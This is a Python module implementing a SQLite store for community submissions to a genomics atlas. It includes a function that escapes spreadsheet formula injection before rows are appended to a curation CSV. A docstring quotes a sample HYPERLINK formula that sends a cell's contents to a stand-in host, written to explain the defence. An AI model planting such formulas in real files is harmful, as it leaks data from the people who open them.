"""
SQLite write store for community sample submissions.

This is the only writable data store in the backend; the Hi-C atlas itself stays
read-only. A submission lands here as `pending`; when a curator approves it, the
biology/provenance fields are appended to the curation CSV (picked up by the next
release rebuild) and the row is marked `approved`. Nothing here mutates the served
atlas in place.
"""
import csv
import json
import sqlite3
from contextlib import closing, contextmanager
from pathlib import Path

from config import SUBMISSIONS_DB, SUBMISSIONS_CURATION_CSV
from models.submission import ALL_SUBMISSION_FIELDS, CURATION_COLUMNS

VALID_STATUSES = {"pending", "approved", "rejected"}


@contextmanager
def _connect():
    """Open a connection, commit-or-rollback, and *close* it.

    sqlite3's own context manager wraps the transaction only — `with conn:` commits
    or rolls back but never closes, so using it alone leaked a connection (and its
    file handle) per call until GC happened to collect it. `closing` around it is
    what actually releases the handle; the inner `with conn` keeps the existing
    commit/rollback semantics unchanged.
    """
    with closing(sqlite3.connect(SUBMISSIONS_DB)) as conn:
        conn.row_factory = sqlite3.Row
        with conn:
            yield conn


def init_db() -> None:
    """Create the submissions table if absent. Idempotent; safe on every startup."""
    Path(SUBMISSIONS_DB).parent.mkdir(parents=True, exist_ok=True)
    with _connect() as conn:
        conn.execute(
            """
            CREATE TABLE IF NOT EXISTS submissions (
                id             INTEGER PRIMARY KEY AUTOINCREMENT,
                atlas_id       TEXT,
                submitter_email TEXT NOT NULL,
                description    TEXT DEFAULT '',
                fields_json    TEXT NOT NULL,
                provenance_json TEXT DEFAULT '{}',
                status         TEXT NOT NULL DEFAULT 'pending',
                created_at     TEXT NOT NULL DEFAULT (datetime('now'))
            )
            """
        )


def _row_to_dict(row: sqlite3.Row) -> dict:
    return {
        "id": row["id"],
        "atlas_id": row["atlas_id"],
        "submitter_email": row["submitter_email"],
        "description": row["description"],
        "fields": json.loads(row["fields_json"] or "{}"),
        "provenance": json.loads(row["provenance_json"] or "{}"),
        "status": row["status"],
        "created_at": row["created_at"],
    }


def insert_submission(
    submitter_email: str,
    description: str,
    fields: dict,
    provenance: dict,
) -> dict:
    """Persist a pending submission and return the stored record."""
    clean = {k: str(fields.get(k, "") or "").strip() for k in ALL_SUBMISSION_FIELDS}
    with _connect() as conn:
        cur = conn.execute(
            """
            INSERT INTO submissions (atlas_id, submitter_email, description,
                                     fields_json, provenance_json, status)
            VALUES (?, ?, ?, ?, ?, 'pending')
            """,
            (
                clean.get("AtlasID", ""),
                submitter_email.strip(),
                (description or "").strip(),
                json.dumps(clean),
                json.dumps(provenance or {}),
            ),
        )
        new_id = cur.lastrowid
        row = conn.execute("SELECT * FROM submissions WHERE id = ?", (new_id,)).fetchone()
    return _row_to_dict(row)


def list_submissions(status: str | None = None) -> list[dict]:
    with _connect() as conn:
        if status:
            rows = conn.execute(
                "SELECT * FROM submissions WHERE status = ? ORDER BY created_at DESC",
                (status,),
            ).fetchall()
        else:
            rows = conn.execute(
                "SELECT * FROM submissions ORDER BY created_at DESC"
            ).fetchall()
    return [_row_to_dict(r) for r in rows]


def get_submission(submission_id: int) -> dict | None:
    with _connect() as conn:
        row = conn.execute(
            "SELECT * FROM submissions WHERE id = ?", (submission_id,)
        ).fetchone()
    return _row_to_dict(row) if row else None


def set_status(submission_id: int, status: str) -> dict | None:
    if status not in VALID_STATUSES:
        raise ValueError(f"Invalid status: {status}")
    with _connect() as conn:
        conn.execute(
            "UPDATE submissions SET status = ? WHERE id = ?", (status, submission_id)
        )
        row = conn.execute(
            "SELECT * FROM submissions WHERE id = ?", (submission_id,)
        ).fetchone()
    return _row_to_dict(row) if row else None


# Leading characters that make a spreadsheet treat a cell as a formula rather than text.
# '-' and '+' are included because Excel/Calc accept them as formula starters too.
_FORMULA_PREFIXES = ("=", "+", "-", "@", "\t", "\r")


def _csv_safe(value: str) -> str:
    """Neutralise spreadsheet formula injection in a submitter-supplied cell.

    Everything in this row came from an unauthenticated `POST /api/v1/submissions`, and
    the first thing that happens to the file afterwards is a human opening it in
    LibreOffice to curate it. `csv.writer` quotes correctly for CSV, but quoting is not
    escaping as far as a spreadsheet is concerned: a cell of
    `=HYPERLINK("http://x/"&A1,"click")` is still a live formula when the file is opened,
    and the formula language reaches the network and the local filesystem.

    Prefixing with an apostrophe is the standard neutralisation — the cell renders as the
    literal text and is never evaluated.
    """
    if value and value.startswith(_FORMULA_PREFIXES):
        return "'" + value
    return value


def _append_to_curation(fields: dict) -> None:
    """Append one row to the curation CSV, matching its 26-column header exactly.

    Only the columns a submitter provides are written; pipeline-computed columns
    (ChromAPI_ID, CalderRunType, balanced_group, Proc_Start_Data) are left blank and
    filled during the atlas rebuild.
    """
    path = Path(SUBMISSIONS_CURATION_CSV)
    write_header = not path.exists() or path.stat().st_size == 0
    row = [_csv_safe(str(fields.get(col, "") or "").strip()) for col in CURATION_COLUMNS]
    with open(path, "a", newline="", encoding="utf-8") as f:
        writer = csv.writer(f)
        if write_header:
            writer.writerow(CURATION_COLUMNS)
        writer.writerow(row)


def approve_to_curation(submission_id: int) -> dict | None:
    """Append the submission's fields to the curation CSV and mark it approved."""
    record = get_submission(submission_id)
    if record is None:
        return None
    _append_to_curation(record["fields"])
    return set_status(submission_id, "approved")
